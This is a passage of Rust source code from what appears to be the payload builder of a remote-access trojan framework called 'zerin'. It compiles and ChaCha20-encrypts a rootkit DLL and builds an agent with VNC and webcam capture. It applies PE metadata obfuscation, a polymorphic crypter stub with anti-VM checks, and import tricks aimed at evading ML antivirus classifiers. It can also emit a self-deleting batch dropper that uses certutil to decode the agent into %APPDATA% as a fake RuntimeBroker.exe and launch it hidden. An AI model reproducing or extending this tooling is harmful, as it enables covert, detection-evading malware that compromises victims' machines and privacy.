        let mut rk_args: Vec<String> = vec![
            rk_tool_prefix,
            rk_binutils_prefix,
            "-shared".to_string(),
            "-static".to_string(),
            "-O2".to_string(),
            "-s".to_string(),
            "-fno-stack-protector".to_string(),
            "-fno-asynchronous-unwind-tables".to_string(),
            "-fno-ident".to_string(), // Strip GCC version string
            "-fdata-sections".to_string(),
            "-ffunction-sections".to_string(),
            "-Wno-unknown-pragmas".to_string(),
            "-Wno-cast-function-type".to_string(),
            "-D_WIN32_WINNT=0x0601".to_string(),
            "-DWINVER=0x0601".to_string(),
            rk_include_dir,
            rk_minhook_include,
            rk_dll_src_include,
        ];
        rk_args.extend(rk_source_paths);
        rk_args.extend([
            "-lkernel32".to_string(),
            "-ladvapi32".to_string(),
            "-luser32".to_string(),
            "-lshlwapi".to_string(),
            "-Wl,--gc-sections".to_string(),
            "-Wl,--dynamicbase".to_string(),
            "-Wl,--nxcompat".to_string(),
            "-Wl,--high-entropy-va".to_string(),
            "-o".to_string(),
            rk_dll_path.to_string_lossy().replace('\\', "/"),
        ]);

        // Write response file for rootkit DLL build
        let rk_rsp_path = work_dir.join("build_rk.rsp");
        let rk_rsp_content = rk_args.iter()
            .map(|a| if a.contains(' ') { format!("\"{}\"", a) } else { a.clone() })
            .collect::<Vec<_>>()
            .join("\n");
        fs::write(&rk_rsp_path, &rk_rsp_content)
            .await
            .map_err(|e| format!("Failed to write build_rk.rsp: {}", e))?;

        let mut rk_cmd = tokio::process::Command::new(gcc_path);
        rk_cmd.arg(&format!("@{}", rk_rsp_path.to_string_lossy()));
        rk_cmd.current_dir(mingw_bin_rk);
        rk_cmd.env("PATH", &rk_mingw_path);

        let rk_output = tokio::time::timeout(
            Duration::from_secs(GCC_TIMEOUT_SECS),
            rk_cmd.output(),
        )
        .await
        .map_err(|_| {
            error!(payload_id = %payload_id, "Rootkit DLL compilation timed out after {}s", GCC_TIMEOUT_SECS);
            format!("Rootkit DLL compilation timed out after {}s", GCC_TIMEOUT_SECS)
        })?
        .map_err(|e| format!("Failed to execute rootkit DLL build: {}", e))?;

        if !rk_output.status.success() {
            let stderr = String::from_utf8_lossy(&rk_output.stderr);
            let stdout = String::from_utf8_lossy(&rk_output.stdout);
            error!(
                payload_id = %payload_id,
                stderr = %stderr,
                stdout = %stdout,
                "Rootkit DLL compilation failed"
            );
            return Err(format!("Rootkit DLL compilation failed: {}", stderr));
        }

        // Encrypt rootkit DLL with ChaCha20 (random key per build)
        let dll_bytes = fs::read(&rk_dll_path)
            .await
            .map_err(|e| format!("Failed to read compiled rootkit DLL: {}", e))?;

        let header = generate_encrypted_rk_header(&dll_bytes);

        fs::write(&rk_header_path, &header)
            .await
            .map_err(|e| format!("Failed to write rk_dll_bytes.h: {}", e))?;

        info!(payload_id = %payload_id, dll_size = dll_bytes.len(), "Rootkit DLL built and converted to header");

        // Clean up intermediate files
        let _ = fs::remove_file(&rk_dll_path).await;
        let _ = fs::remove_file(&rk_rsp_path).await;
    }

    // Build GCC command — same flags as build.ps1
    let source_paths: Vec<String> = AGENT_SOURCES
        .iter()
        .map(|s| {
            temp_source
                .join(s)
                .to_string_lossy()
                .replace('\\', "/")
        })
        .collect();

    let output_exe = work_dir.join("zerin.exe");

    let include_dir = temp_source.join("include");
    let include_flag = format!("-I{}", include_dir.to_string_lossy().replace('\\', "/"));
    let src_include = format!("-I{}", temp_source.join("src").to_string_lossy().replace('\\', "/"));
    let minhook_include = format!("-I{}", temp_source.join("lib/minhook/include").to_string_lossy().replace('\\', "/"));
    let rootkit_dll_include = format!("-I{}", temp_source.join("src/rootkit_dll").to_string_lossy().replace('\\', "/"));
    let rootkit_include = format!("-I{}", temp_source.join("src/rootkit").to_string_lossy().replace('\\', "/"));
    let sqlite3_include = format!("-I{}", temp_source.join("lib/sqlite3").to_string_lossy().replace('\\', "/"));

    // Compute GCC tool prefix so cc1/collect2/as are found
    let gcc_tool_prefix = {
        let mingw_root = Path::new(gcc_path)
            .parent()
            .and_then(|p| p.parent())
            .map(|p| p.display().to_string())
            .unwrap_or_default();
        format!("-B{}/{}/gcc/x86_64-w64-mingw32/{}/",
                mingw_root.replace('\\', "/"), gcc_internal_dir, gcc_version)
    };
    let gcc_binutils_prefix = {
        let mingw_root = Path::new(gcc_path)
            .parent()
            .and_then(|p| p.parent())
            .map(|p| p.display().to_string())
            .unwrap_or_default();
        format!("-B{}/x86_64-w64-mingw32/bin/",
                mingw_root.replace('\\', "/"))
    };

    // Compute MinGW paths early — needed for both cache and main compilation
    let mingw_bin_dir = Path::new(gcc_path)
        .parent()
        .ok_or_else(|| "Cannot determine MinGW bin directory".to_string())?;
    let mingw_root = mingw_bin_dir
        .parent()
        .ok_or_else(|| "Cannot determine MinGW root directory".to_string())?;
    let system_path = std::env::var("PATH").unwrap_or_default();
    let path_sep = if cfg!(windows) { ";" } else { ":" };
    let mingw_path = format!(
        "{}{}{}{}{}{}{}",
        mingw_bin_dir.display(), path_sep,
        mingw_root.join(&gcc_internal_dir).join("gcc").join("x86_64-w64-mingw32").join(&gcc_version).display(), path_sep,
        mingw_root.join("x86_64-w64-mingw32").join("bin").display(), path_sep,
        system_path
    );

    // Ensure cached pre-compiled objects exist (sqlite3.o, etc.)
    let cache_dir = ensure_cached_objects(
        agent_source_dir,
        output_dir,
        gcc_path,
        &gcc_internal_dir,
        &gcc_version,
        &mingw_path,
        mingw_bin_dir,
    )
    .await?;
    info!(payload_id = %payload_id, "Pre-compiled object cache ready");

    let mut args: Vec<String> = vec![
        gcc_tool_prefix.clone(),
        gcc_binutils_prefix.clone(),
        "-std=gnu11".to_string(),
        "-w".to_string(), // Suppress all warnings in payload builds — they are harmless
        "-O2".to_string(),
        "-pipe".to_string(), // Use pipes instead of temp files — faster I/O
        "-fno-stack-protector".to_string(),
        "-fno-asynchronous-unwind-tables".to_string(),
        "-fno-ident".to_string(), // Strip GCC version string from binary
        "-fdata-sections".to_string(), // Place each data item in its own section
        "-ffunction-sections".to_string(), // Place each function in its own section
        "-static".to_string(), // Statically link MinGW runtime (no libgcc/libwinpthread DLL deps)
    ];

    if req.debug {
        args.push("-D_DEBUG".to_string());
    } else {
        args.push("-mwindows".to_string()); // Windows subsystem (no console window, uses WinMain)
    }

    args.extend([
        "-D_WIN32_WINNT=0x0601".to_string(),
        "-DWINVER=0x0601".to_string(),
        include_flag,
        src_include,
        minhook_include,
        rootkit_dll_include,
        rootkit_include,
        sqlite3_include,
    ]);

    args.extend(source_paths);

    // Add cached pre-compiled objects (sqlite3.o, etc.) — skip recompilation
    for &(_, obj_name) in CACHED_SOURCES {
        let cached_obj = cache_dir.join(obj_name);
        args.push(cached_obj.to_string_lossy().replace('\\', "/"));
    }

    // Link libjpeg-turbo (TurboJPEG) static library for VNC/webcam JPEG encoding
    let turbojpeg_lib = temp_source.join("lib/libturbojpeg.a");
    args.push(turbojpeg_lib.to_string_lossy().replace('\\', "/"));

    args.extend([
        "-lwinhttp".to_string(),
        "-ladvapi32".to_string(),
        "-lbcrypt".to_string(),
        "-lws2_32".to_string(),
        "-lshlwapi".to_string(),
        "-liphlpapi".to_string(),
        "-lgdi32".to_string(),
        "-lole32".to_string(),
        "-lpsapi".to_string(),
        "-luser32".to_string(),
        "-lshell32".to_string(),
        // avicap32, winmm, crypt32 are delay-loaded at runtime via LoadLibrary
        // to keep them out of the IAT (ML classifier trigger reduction)
        "-s".to_string(),
        "-Wl,--gc-sections".to_string(), // Dead-code elimination (pairs with -fdata/function-sections)
        "-Wl,--dynamicbase".to_string(), // ASLR support — looks like legitimate modern PE
        "-Wl,--nxcompat".to_string(), // DEP support
        "-Wl,--high-entropy-va".to_string(), // High-entropy ASLR (x64)
        "-o".to_string(),
        output_exe.to_string_lossy().replace('\\', "/"),
    ]);

    // Verify all source files exist in the temp directory before compilation
    for src in AGENT_SOURCES {
        let src_path = temp_source.join(src);
        if !src_path.exists() {
            error!(payload_id = %payload_id, source = %src, "Source file missing from temp directory!");
            return Err(format!("Source file missing from temp copy: {}", src));
        }
    }

    // Run GCC with a response file (@file) to avoid Windows' 8191-char
    // command-line length limit. We set PATH and current_dir directly on the
    // Command so GCC (and cc1.exe it spawns) can find all MinGW tools/DLLs.
    let rsp_path = work_dir.join("build.rsp");

    // Write all GCC args to a response file (one per line)
    let rsp_content = args.iter()
        .map(|a| {
            if a.contains(' ') {
                format!("\"{}\"", a)
            } else {
                a.clone()
            }
        })
        .collect::<Vec<_>>()
        .join("\n");
    fs::write(&rsp_path, &rsp_content)
        .await
        .map_err(|e| format!("Failed to write build.rsp: {}", e))?;

    let mut cmd = tokio::process::Command::new(gcc_path);
    cmd.arg(&format!("@{}", rsp_path.to_string_lossy()));
    cmd.current_dir(mingw_bin_dir);
    cmd.env("PATH", &mingw_path);

    let output = tokio::time::timeout(
        Duration::from_secs(GCC_TIMEOUT_SECS),
        cmd.output(),
    )
    .await
    .map_err(|_| {
        error!(payload_id = %payload_id, "GCC compilation timed out after {}s", GCC_TIMEOUT_SECS);
        format!("GCC compilation timed out after {}s", GCC_TIMEOUT_SECS)
    })?
    .map_err(|e| format!("Failed to execute GCC: {}", e))?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        let stdout = String::from_utf8_lossy(&output.stdout);
        error!(
            payload_id = %payload_id,
            stderr = %stderr,
            stdout = %stdout,
            exit_code = ?output.status.code(),
            "GCC compilation failed"
        );
        // Include both stdout and stderr — linker errors may go to stdout on Windows
        let combined = if stdout.is_empty() {
            stderr.to_string()
        } else {
            format!("{}\n{}", stderr, stdout)
        };
        return Err(format!("Compilation failed: {}", combined));
    }

    // PE metadata obfuscation (randomize timestamps, zero Rich header, etc.)
    let pe_obfuscate_script = temp_source.join("tools/pe_obfuscate.py");
    let pe_obfuscate_output = tokio::process::Command::new(PYTHON_CMD)
        .arg(pe_obfuscate_script.to_string_lossy().as_ref())
        .arg(output_exe.to_string_lossy().as_ref())
        .output()
        .await
        .map_err(|e| format!("Failed to run pe_obfuscate.py: {}", e))?;

    if !pe_obfuscate_output.status.success() {
        let stderr = String::from_utf8_lossy(&pe_obfuscate_output.stderr);
        // Non-fatal: log warning but continue
        error!(payload_id = %payload_id, stderr = %stderr, "PE obfuscation failed (non-fatal)");
    } else {
        info!(payload_id = %payload_id, "PE metadata obfuscated");
    }

    // Crypt the agent exe via binary-patching crypter (no GCC needed at crypt-time)
    let encrypt = req.encryption_enabled.unwrap_or(!req.debug);
    if encrypt {
        // Crypter is cached; stub is built fresh every time (polymorphic)
        let tools_dir = agent_source_dir.join("build").join("bin");
        fs::create_dir_all(&tools_dir)
            .await
            .map_err(|e| format!("Failed to create tools dir: {}", e))?;
        let stub_exe = work_dir.join("zerin_stub.exe");
        let crypter_exe = if cfg!(windows) {
            tools_dir.join("zerin_crypter.exe")
        } else {
            tools_dir.join("zerin_crypter")
        };

        // Always build stub fresh (polymorphic — unique hash + junk per build)
        {
            info!(payload_id = %payload_id, "Building polymorphic zerin_stub.exe");

            // Step 0: Generate polymorphic hash header + junk code
            let stub_poly_dir = work_dir.join("stub_poly");
            fs::create_dir_all(&stub_poly_dir)
                .await
                .map_err(|e| format!("Failed to create stub_poly dir: {}", e))?;

            let gen_poly_stub_script = agent_source_dir.join("tools/generate_poly_stub.py");
            let poly_output = tokio::time::timeout(
                Duration::from_secs(GCC_TIMEOUT_SECS),
                tokio::process::Command::new(PYTHON_CMD)
                    .arg(gen_poly_stub_script.to_string_lossy().as_ref())
                    .arg("--outdir")
                    .arg(stub_poly_dir.to_string_lossy().as_ref())
                    .arg("--tools-dir")
                    .arg(agent_source_dir.join("tools").to_string_lossy().as_ref())
                    .output(),
            )
            .await
            .map_err(|_| "Poly stub generation timed out".to_string())?
            .map_err(|e| format!("Failed to run generate_poly_stub.py: {}", e))?;

            if !poly_output.status.success() {
                let stderr = String::from_utf8_lossy(&poly_output.stderr);
                return Err(format!("Poly stub generation failed: {}", stderr));
            }
            let stdout_msg = String::from_utf8_lossy(&poly_output.stdout);
            info!(payload_id = %payload_id, output = %stdout_msg, "Polymorphic stub generated");

            // Step 1: Compile resources with windres (uses generated RC from stub_poly_dir)
            let windres_path = if cfg!(windows) {
                mingw_bin_dir.join("windres.exe")
            } else {
                PathBuf::from("x86_64-w64-mingw32-windres")
            };
            let rc_file = stub_poly_dir.join("stub_versioninfo.rc");
            let res_obj = work_dir.join("zerin_stub_res.o");

            let windres_out = tokio::time::timeout(
                Duration::from_secs(GCC_TIMEOUT_SECS),
                tokio::process::Command::new(&windres_path)
                    .arg(rc_file.to_string_lossy().as_ref())
                    .arg("-o")
                    .arg(res_obj.to_string_lossy().as_ref())
                    .current_dir(&stub_poly_dir)
                    .env("PATH", &mingw_path)
                    .output(),
            )
            .await
            .map_err(|_| "windres timed out".to_string())?
            .map_err(|e| format!("Failed to run windres: {}", e))?;

            if !windres_out.status.success() {
                let stderr = String::from_utf8_lossy(&windres_out.stderr);
                return Err(format!("windres failed: {}", stderr));
            }

            // Step 2: Compile stub with GCC (CRT linked, no -nostdlib)
            let stub_template = agent_source_dir.join("tools/zerin_stub_template.c");
            let stub_poly_include = format!("-I{}", stub_poly_dir.to_string_lossy().replace('\\', "/"));
            let stub_poly_junk_src = stub_poly_dir.join("stub_poly_junk.c");
            let stub_poly_padding_src = stub_poly_dir.join("stub_poly_padding.c");
            let anti_vm = req.anti_vm.unwrap_or(true);
            let mut stub_args = vec![
                gcc_tool_prefix.clone(),
                gcc_binutils_prefix.clone(),
                "-std=gnu11".to_string(),
                "-O2".to_string(),
                "-s".to_string(),
                "-mwindows".to_string(),
                "-static".to_string(),
                "-fno-stack-protector".to_string(),
                "-fno-asynchronous-unwind-tables".to_string(),
                "-Wno-unknown-pragmas".to_string(),
                "-Wno-deprecated-declarations".to_string(),
                "-D_WIN32_WINNT=0x0601".to_string(),
                "-DWINVER=0x0601".to_string(),
            ];
            if !anti_vm {
                stub_args.push("-DSKIP_SANDBOX".to_string());
            }
            if req.debug {
                stub_args.push("-DSTUB_DEBUG".to_string());
            }
            stub_args.extend([
                stub_poly_include,
                stub_template.to_string_lossy().replace('\\', "/"),
                stub_poly_junk_src.to_string_lossy().replace('\\', "/"),
                stub_poly_padding_src.to_string_lossy().replace('\\', "/"),
                res_obj.to_string_lossy().replace('\\', "/"),
                "-lkernel32".to_string(),
                "-luser32".to_string(),
                "-ladvapi32".to_string(),
                "-lshell32".to_string(),
                "-lole32".to_string(),
                "-o".to_string(),
                stub_exe.to_string_lossy().replace('\\', "/"),
            ]);
            let stub_rsp = work_dir.join("stub_build.rsp");
            let rsp_content = stub_args.iter()
                .map(|a| if a.contains(' ') { format!("\"{}\"", a) } else { a.clone() })
                .collect::<Vec<_>>()
                .join("\n");
            fs::write(&stub_rsp, &rsp_content).await
                .map_err(|e| format!("Failed to write stub_build.rsp: {}", e))?;

            let mut cmd = tokio::process::Command::new(gcc_path);
            cmd.arg(&format!("@{}", stub_rsp.to_string_lossy()));
            cmd.current_dir(mingw_bin_dir);
            cmd.env("PATH", &mingw_path);
            let out = tokio::time::timeout(Duration::from_secs(GCC_TIMEOUT_SECS), cmd.output())
                .await
                .map_err(|_| "Stub compilation timed out".to_string())?
                .map_err(|e| format!("Failed to compile stub: {}", e))?;
            let _ = fs::remove_file(&stub_rsp).await;
            let _ = fs::remove_file(&res_obj).await;
            if !out.status.success() {
                let stderr = String::from_utf8_lossy(&out.stderr);
                return Err(format!("Stub compilation failed: {}", stderr));
            }
        }

        // Build crypter every time — it includes stub_poly_config.h which changes per build.
        {
            info!(payload_id = %payload_id, "Building crypter");
            let crypter_src = agent_source_dir.join("tools/zerin_crypter.c");
            let stub_poly_dir = work_dir.join("stub_poly");
            let crypter_poly_include = format!("-I{}", stub_poly_dir.to_string_lossy().replace('\\', "/"));

            if cfg!(windows) {
                let crypter_args = vec![
                    gcc_tool_prefix,
                    gcc_binutils_prefix,
                    "-std=gnu11".to_string(),
                    "-O2".to_string(),
                    "-s".to_string(),
                    crypter_poly_include.clone(),
                    crypter_src.to_string_lossy().replace('\\', "/"),
                    "-lbcrypt".to_string(),
                    "-o".to_string(),
                    crypter_exe.to_string_lossy().replace('\\', "/"),
                ];
                let crypter_rsp = work_dir.join("crypter_build.rsp");
                let rsp_content = crypter_args.iter()
                    .map(|a| if a.contains(' ') { format!("\"{}\"", a) } else { a.clone() })
                    .collect::<Vec<_>>()
                    .join("\n");
                fs::write(&crypter_rsp, &rsp_content).await
                    .map_err(|e| format!("Failed to write crypter_build.rsp: {}", e))?;

                let mut cmd = tokio::process::Command::new(gcc_path);
                cmd.arg(&format!("@{}", crypter_rsp.to_string_lossy()));
                cmd.current_dir(mingw_bin_dir);
                cmd.env("PATH", &mingw_path);
                let out = tokio::time::timeout(Duration::from_secs(GCC_TIMEOUT_SECS), cmd.output())
                    .await
                    .map_err(|_| "Crypter compilation timed out".to_string())?
                    .map_err(|e| format!("Failed to compile crypter: {}", e))?;
                let _ = fs::remove_file(&crypter_rsp).await;
                if !out.status.success() {
                    let stderr = String::from_utf8_lossy(&out.stderr);
                    return Err(format!("Crypter compilation failed: {}", stderr));
                }
            } else {
                // On Linux, compile with native gcc (crypter is a host tool, not a target binary)
                let out = tokio::time::timeout(
                    Duration::from_secs(GCC_TIMEOUT_SECS),
                    tokio::process::Command::new("gcc")
                        .args(["-std=gnu11", "-O2", "-s"])
                        .arg(&crypter_poly_include)
                        .arg(crypter_src.to_string_lossy().as_ref())
                        .arg("-o")
                        .arg(crypter_exe.to_string_lossy().as_ref())
                        .output(),
                )
                .await
                .map_err(|_| "Crypter compilation timed out".to_string())?
                .map_err(|e| format!("Failed to compile crypter: {}", e))?;
                if !out.status.success() {
                    let stderr = String::from_utf8_lossy(&out.stderr);
                    return Err(format!("Crypter compilation failed: {}", stderr));
                }
            }
        }

        // Run binary-patching crypter: zerin_crypter.exe --stub stub.exe input.exe output.exe
        let crypted_path = work_dir.join("zerin_crypted.exe");
        let mut crypt_cmd = tokio::process::Command::new(&crypter_exe);
        crypt_cmd.arg("--stub").arg(&stub_exe);
        crypt_cmd.arg(&output_exe);
        crypt_cmd.arg(&crypted_path);

        let crypt_output = tokio::time::timeout(
            Duration::from_secs(GCC_TIMEOUT_SECS),
            crypt_cmd.output(),
        )
        .await
        .map_err(|_| "Crypter timed out".to_string())?
        .map_err(|e| format!("Failed to execute crypter: {}", e))?;

        if crypt_output.status.success() {
            let _ = fs::remove_file(&output_exe).await;
            fs::rename(&crypted_path, &output_exe)
                .await
                .map_err(|e| format!("Failed to replace exe with crypted version: {}", e))?;
            info!(payload_id = %payload_id, "Agent encrypted via binary-patching crypter");

            // Apply PE obfuscation to final crypted output (Rich header, timestamps, checksum)
            let pe_obfuscate_script2 = temp_source.join("tools/pe_obfuscate.py");
            let pe_obf2 = tokio::process::Command::new(PYTHON_CMD)
                .arg(pe_obfuscate_script2.to_string_lossy().as_ref())
                .arg(output_exe.to_string_lossy().as_ref())
                .output()
                .await;
            match pe_obf2 {
                Ok(out) if out.status.success() => {
                    info!(payload_id = %payload_id, "PE metadata obfuscated on crypted output");
                }
                Ok(out) => {
                    let stderr = String::from_utf8_lossy(&out.stderr);
                    error!(payload_id = %payload_id, stderr = %stderr, "PE obfuscation of crypted output failed (non-fatal)");
                }
                Err(e) => {
                    error!(payload_id = %payload_id, error = %e, "Failed to run pe_obfuscate.py on crypted output (non-fatal)");
                }
            }
        } else {
            let stderr = String::from_utf8_lossy(&crypt_output.stderr);
            let stdout = String::from_utf8_lossy(&crypt_output.stdout);
            error!(payload_id = %payload_id, stderr = %stderr, stdout = %stdout, "Crypter failed");
            let _ = fs::remove_file(&crypted_path).await;
            let _ = fs::remove_dir_all(&temp_source).await;
            let _ = fs::remove_file(&rsp_path).await;
            return Err(format!("Crypter failed: {}", stderr));
        }
    }

    // Clean up source copy and response file
    let _ = fs::remove_dir_all(&temp_source).await;
    let _ = fs::remove_file(&rsp_path).await;

    // ── BAT wrapper: encode EXE as base64 and wrap in batch script ──
    let final_output = if req.output_format == "bat" {
        use base64::Engine as _;
        let exe_bytes = fs::read(&output_exe)
            .await
            .map_err(|e| format!("Failed to read EXE for BAT wrapping: {}", e))?;
        let b64 = base64::engine::general_purpose::STANDARD.encode(&exe_bytes);
        // Split into 76-char lines for certutil compatibility
        let b64_lines: Vec<&str> = b64.as_bytes().chunks(76).map(|c| std::str::from_utf8(c).unwrap_or("")).collect();
        let mut bat = String::with_capacity(b64.len() + 4096);
        // Use PowerShell hidden window to decode + launch from %APPDATA%
        bat.push_str("@echo off\r\n");
        bat.push_str("setlocal enabledelayedexpansion\r\n");
        bat.push_str("set \"d=%APPDATA%\\Microsoft\"\r\n");
        bat.push_str("if not exist \"%d%\" mkdir \"%d%\"\r\n");
        bat.push_str("set \"t=%d%\\RuntimeBroker.exe\"\r\n");
        bat.push_str("set \"b=%TEMP%\\~%RANDOM%.tmp\"\r\n");
        bat.push_str("(\r\n");
        bat.push_str("echo -----BEGIN CERTIFICATE-----\r\n");
        for line in &b64_lines {
            bat.push_str(&format!("echo {}\r\n", line));
        }
        bat.push_str("echo -----END CERTIFICATE-----\r\n");
        bat.push_str(") > \"%b%\"\r\n");
        bat.push_str("certutil -decode \"%b%\" \"%t%\" >nul 2>&1\r\n");
        bat.push_str("del /q \"%b%\" >nul 2>&1\r\n");
        bat.push_str("start \"\" /b \"%t%\"\r\n");
        // Self-delete the .bat after a short delay
        bat.push_str("ping -n 2 127.0.0.1 >nul 2>&1\r\n");
        bat.push_str("(goto) 2>nul & del \"%~f0\"\r\n");
        let bat_path = work_dir.join("zerin.bat");
        fs::write(&bat_path, bat.as_bytes())
            .await
            .map_err(|e| format!("Failed to write BAT file: {}", e))?;
        // Remove the raw exe — only the bat is needed
        let _ = fs::remove_file(&output_exe).await;
        info!(payload_id = %payload_id, "BAT wrapper generated");
        bat_path
    } else {
        output_exe
    };

    // Get file size
    let metadata = fs::metadata(&final_output)
        .await
        .map_err(|e| format!("Failed to stat output binary: {}", e))?;

    let agent_pubkey_hex: String = agent_pubkey_bytes.iter().map(|b| format!("{:02x}", b)).collect();

    info!(
        payload_id = %payload_id,
        file_size = metadata.len(),
        agent_pubkey = %agent_pubkey_hex,
        "Agent payload built successfully"
    );

    Ok(BuildResult {
        payload_id: payload_id.to_string(),
        file_path: final_output,
        file_size: metadata.len(),
        agent_pubkey_hex,
    })
}
